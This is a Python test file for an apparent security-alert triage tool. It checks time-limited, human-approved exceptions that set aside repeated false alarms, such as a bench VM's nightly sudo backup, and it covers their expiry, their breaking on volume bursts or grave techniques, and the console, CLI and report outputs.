    assert any("unreadable" in r.getMessage() for r in caplog.records)


_WORKER = textwrap.dedent("""
    import json, sys
    from datetime import datetime, timedelta, timezone
    from pathlib import Path
    from glorfindel import gate_exceptions as gx
    gx.STORE, gx.JOURNAL = Path(sys.argv[1]), Path(sys.argv[2])
    data = json.loads(sys.argv[3])
    now = datetime.fromisoformat(sys.argv[4])
    for i in range(int(sys.argv[5])):
        assert gx.screen(data, now=now + timedelta(seconds=i), dry_run=True).startswith(gx.SET_ASIDE)
""")


@pytest.mark.skipif(sys.platform == "win32", reason="flock: POSIX only")
def test_two_processes_lose_no_count():
    now = datetime.now(timezone.utc)
    motif = gx.motif_of(_sudo())
    x = {**motif, "vm": _vm().lower(), "base": 1000, "recent": [], "set_aside": 0, "accepted_at": now.isoformat(),
         "expires_at": (now + timedelta(days=7)).isoformat()}
    gx._save({**gx._fresh(now), "exceptions": {gx.key_of(_vm(), motif): x}})
    env = {**os.environ, "PYTHONPATH": str(Path(__file__).resolve().parents[2])}
    procs = [subprocess.Popen([sys.executable, "-c", _WORKER, str(gx.STORE), str(gx.JOURNAL), json.dumps(_sudo()),
                               now.isoformat(), "15"], env=env) for _ in range(2)]
    for p in procs:
        assert p.wait(timeout=120) == 0
    st = json.loads(gx.STORE.read_text())
    assert st["set_aside_total"] == 30 and next(iter(st["exceptions"].values()))["set_aside"] == 30
    assert len(gx.JOURNAL.read_text().splitlines()) == 30


# ── the first real case: the scheduled backup of a bench VM ──────────────────────────────────────

def test_the_bench_backup_three_false_alarms_proposed_accepted_its_term_then_a_jump_of_volume():
    """The cron of a bench VM that makes its backup each night under sudo (seen at the run of 29/11): three
    nights, three cards judged « False alarm »; the proposal; accepted; the next nights set aside, counted;
    the seven days over, the backup goes to the model again; three new false alarms, a new proposal, accepted;
    then a burst of the same command in an hour breaks it, said."""
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    assert gx.refresh() == 1
    proposal = _cards(gx.PROPOSAL_TYPE)[0]
    assert "seven days" in proposal["reason"] and "Never a grave technique" in proposal["reason"]
    escalations.answer_exception(proposal["id"], True)
    gx.refresh()
    for n in (4, 5):
        state, why, _w = _night(gate, clock, graph, n)
        assert state is None and why.startswith(gx.SET_ASIDE)
    assert gx.view()["vms"][VM]["set_aside"] == 2
    # The term: seven days later (its date moved back here), the exception is over — the watch's pass ends it.
    st = json.loads(gx.STORE.read_text())
    (key,) = st["exceptions"]
    x = st["exceptions"][key]
    assert gx._parse(x["expires_at"]) - gx._parse(x["accepted_at"]) == timedelta(days=7)
    x["expires_at"] = (datetime.now(timezone.utc) - timedelta(seconds=1)).isoformat()
    gx._save(st)
    gx.refresh()
    assert not json.loads(gx.STORE.read_text())["exceptions"]
    state, _why, _w = _night(gate, clock, graph, 6)
    assert state is not None                                         # to the model again
    escalations.resolve(_cards("low_confidence")[-1]["id"])          # seen, not judged
    _three_false_alarms(gate, clock, graph, start=7)
    assert gx.refresh() == 1
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[-1]["id"], True)
    gx.refresh()
    t = datetime.now(timezone.utc)
    for i in range(3):
        assert gx.screen(_sudo(sid=str(30 + i)), now=t + timedelta(minutes=i)).startswith(gx.SET_ASIDE)
    clock.t += NIGHT
    state, _why, _w = decide_or_card(_sudo(sid="40"), graph, gate)
    assert state is not None                                         # the fourth in the hour: to the model
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "volume"
    assert len(_cards(gx.BROKEN_TYPE)) == 1
    s = gx.summary()
    assert (s["proposed"], s["accepted"], s["expired"], s["broken"], s["set_aside"]) == (2, 2, 1, {"volume": 1}, 5)


# ── the surfaces: the console, the report, the CLI ───────────────────────────────────────────────

def test_the_console_says_the_count_and_answers_the_card(monkeypatch):
    pytest.importorskip("fastapi")
    pytest.importorskip("httpx")
    from .console_client import console
    monkeypatch.delenv("GLORFINDEL_WARROOM_TOKEN", raising=False)
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    client = console()
    card = _cards(gx.PROPOSAL_TYPE)[0]
    assert client.post(f"/api/escalations/{card['id']}/exception", json={"answer": "maybe"}).json()["error"]
    answered = client.post(f"/api/escalations/{card['id']}/exception", json={"answer": "accept"}).json()
    assert answered.get("ok"), answered
    gx.refresh()
    gx.screen(_sudo(sid="8"))
    gate = client.get("/api/state").json()["gate"]
    assert gate["total"] == 1 and gate["vms"][VM]["set_aside"] == 1
    js = (Path(__file__).resolve().parents[2] / "eregion_console/static/glorfindel.js").read_text()
    assert "${_setAsideBand(resource_id)}" in js and "'gate_exception_proposed', 'gate_exception_broken']" in js


def test_the_report_and_the_cli_say_it():
    from click.testing import CliRunner
    from glorfindel.cli import cli
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    card = _cards(gx.PROPOSAL_TYPE)[0]
    runner = CliRunner()
    out = runner.invoke(cli, ["exception", "accept", card["id"][:8]])
    assert out.exit_code == 0, out.output
    assert runner.invoke(cli, ["exception", "accept", card["id"][:8]]).exit_code != 0       # once
    gx.refresh()
    gx.screen(_sudo(sid="8"))
    out = runner.invoke(cli, ["report", "--since", "all"])
    assert out.exit_code == 0, out.output
    assert "Set aside by an accepted exception (PRT3): 1" in out.output
    out = runner.invoke(cli, ["report", "--since", "all", "--json"])
    assert json.loads(out.output)["gate"]["set_aside"] == 1
    listed = runner.invoke(cli, ["exception", "list"])
    assert listed.exit_code == 0 and "SET ASIDE 1" in listed.output


# ── the review of PRT3: the fixes ─────────────────────────────────────────────────────────────────

def test_a_card_folded_outside_a_decision_in_flight_is_mixed():
    """A queue full (`_left`) writes its card outside `in_flight`: what it folds is not read — never one motif."""
    graph, gate = _Graph(), DecisionGate(clock=_Clock())
    decide_or_card(_sudo(sid="1"), graph, gate)
    assert "motif_mixed" not in _cards("low_confidence")[0]
    escalations.record(signal_id="x", resource_id=_vm(), action="", escalation_type="low_confidence", reason="x")
    (card,) = _cards("low_confidence")
    assert card["occurrences"] == 2 and card["motif_mixed"] is True


def test_a_refusal_is_never_forgotten_after_fifty_other_ends():
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[-1]["id"], False)
    gx.refresh()
    st = json.loads(gx.STORE.read_text())
    now = datetime.now(timezone.utc)
    for i in range(gx.ENDED_KEPT + 5):
        gx._end(st, f"other-{i}", "expired", now)
    gx._save(st)
    assert all(x["key"].startswith("other-") for x in json.loads(gx.STORE.read_text())["ended"])
    assert gx.refresh() == 0 and len(_cards(gx.PROPOSAL_TYPE)) == 1


def test_a_proposal_closed_without_an_answer_is_a_refusal_said_and_listed_with_its_card():
    from click.testing import CliRunner
    from glorfindel.cli import cli
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    card = _cards(gx.PROPOSAL_TYPE)[0]
    listed = CliRunner().invoke(cli, ["exception", "list"])
    assert listed.exit_code == 0 and f"card {card['id'][:8]}" in listed.output
    escalations.resolve(card["id"])                    # acknowledged, never answered
    said: list = []
    gx.refresh(say=said.append)
    st = json.loads(gx.STORE.read_text())
    assert not st["exceptions"] and not st["proposals"] and st["ended"][-1]["why"] == "closed"
    assert any("sans réponse" in x for x in said)
    journal = [json.loads(x) for x in gx.JOURNAL.read_text().splitlines()]
    assert journal[-1]["event"] == "refused" and journal[-1]["why"] == "closed without an answer"
    assert gx.refresh() == 0                           # three new false alarms needed


def test_a_grave_technique_of_the_control_plane_breaks_the_vms_exceptions_and_sets_nothing_aside():
    clock, graph, gate, key = _live_exception()
    plane = {**_ransomware(), "context": {**_ransomware()["context"], "plane": "control"}}
    assert not dq.calls_model(plane)
    assert gx.screen(plane) == ""
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "grave"
    low_plane = {**_sudo(sid="8"), "context": {**_sudo()["context"], "plane": "control"}}
    _live_exception()
    assert gx.screen(low_plane) == ""                  # an ordinary of the control plane: neither set aside nor breaks


def test_the_base_is_the_lowest_hourly_rate_of_the_false_alarms():
    t = datetime(2026, 11, 20, 2, tzinfo=timezone.utc)
    week = {"occurrences": 7, "first_seen": t.isoformat(), "last_seen": (t + timedelta(days=6)).isoformat()}
    burst = {"occurrences": 3, "first_seen": t.isoformat(), "last_seen": (t + timedelta(minutes=10)).isoformat()}
    hours = {"occurrences": 12, "first_seen": t.isoformat(), "last_seen": (t + timedelta(hours=4)).isoformat()}
    assert (gx.hourly(week), gx.hourly(burst), gx.hourly(hours)) == (1, 3, 3)
    assert gx.hourly({"occurrences": 5}) == 1          # unreadable: the safe side
    # Proposed on such cards: the lowest rate is the base.
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    lines = [json.loads(x) for x in escalations._STORE.read_text().splitlines()]
    for e in lines:
        if e.get("escalation_type") == "low_confidence":
            e.update(week)
    escalations._STORE.write_text("".join(json.dumps(e) + "\n" for e in lines))
    gx.refresh()
    assert _cards(gx.PROPOSAL_TYPE)[0]["gate_exception"]["base"] == 1


def test_the_view_is_by_the_vms_full_id_and_the_live_count_leaves_the_expired_out():
    now = datetime.now(timezone.utc)
    other = _vm("vm-example-01").replace("rg-example", "rg-other").lower()
    motif = gx.motif_of(_sudo())
    live = {**motif, "vm": VM, "base": 1, "recent": [], "set_aside": 2, "accepted_at": now.isoformat(),
            "expires_at": (now + timedelta(days=1)).isoformat()}
    gone = {**live, "vm": other, "expires_at": (now - timedelta(seconds=1)).isoformat()}
    gx._save({**gx._fresh(now), "exceptions": {"a": live, "b": gone}})
    v = gx.view()
    assert list(v["vms"]) == [VM] and v["vms"][VM]["name"] == "vm-example-01"
    assert gx.summary()["live"] == 1


def test_a_late_waiter_keeps_its_age_the_120_s_hold_even_when_it_comes_back_late():
    """A waiting one not back in time no longer holds the others, but keeps its arrival and its age (review)."""
    clock = _Clock()
    gate = DecisionGate(clock=clock, per_min=1, low_per_min=0)
    fill = _ransomware(vm=_vm("vm-fill"))
    _kind, _why, ticket = gate.admit(fill, order=(1, 0))
    old, newer = _ransomware(vm=_vm("vm-web-03")), _ransomware(vm=_vm("vm-db-prod"))
    assert gate.admit(old, order=(1, 0))[0] == "wait"
    clock.t += dq.IN_FLIGHT_RECHECK_S + dq.ORDER_STALE_S + 10              # back late: stale meanwhile
    gate.spent(fill, {"signal": fill}, ticket)
    other = _ransomware(vm=_vm("vm-web-04"))
    kind, _why, ticket = gate.admit(other, order=(1, 0))
    assert kind == ""                                  # the stale one held it not: the room taken meanwhile
    assert gate.admit(old, order=(1, 0))[0] == "wait"  # back late
    clock.t = 1000 + dq.ORDER_AGE_S
    assert gate.admit(old, order=(1, 0))[0] == "wait"
    assert gate.admit(newer, order=(0, 0))[0] == "wait"
    gate.spent(other, {"signal": other}, ticket)
    assert gate.admit(newer, order=(0, 0))[0] == "order"
    assert gate.admit(old, order=(1, 0))[0] == ""
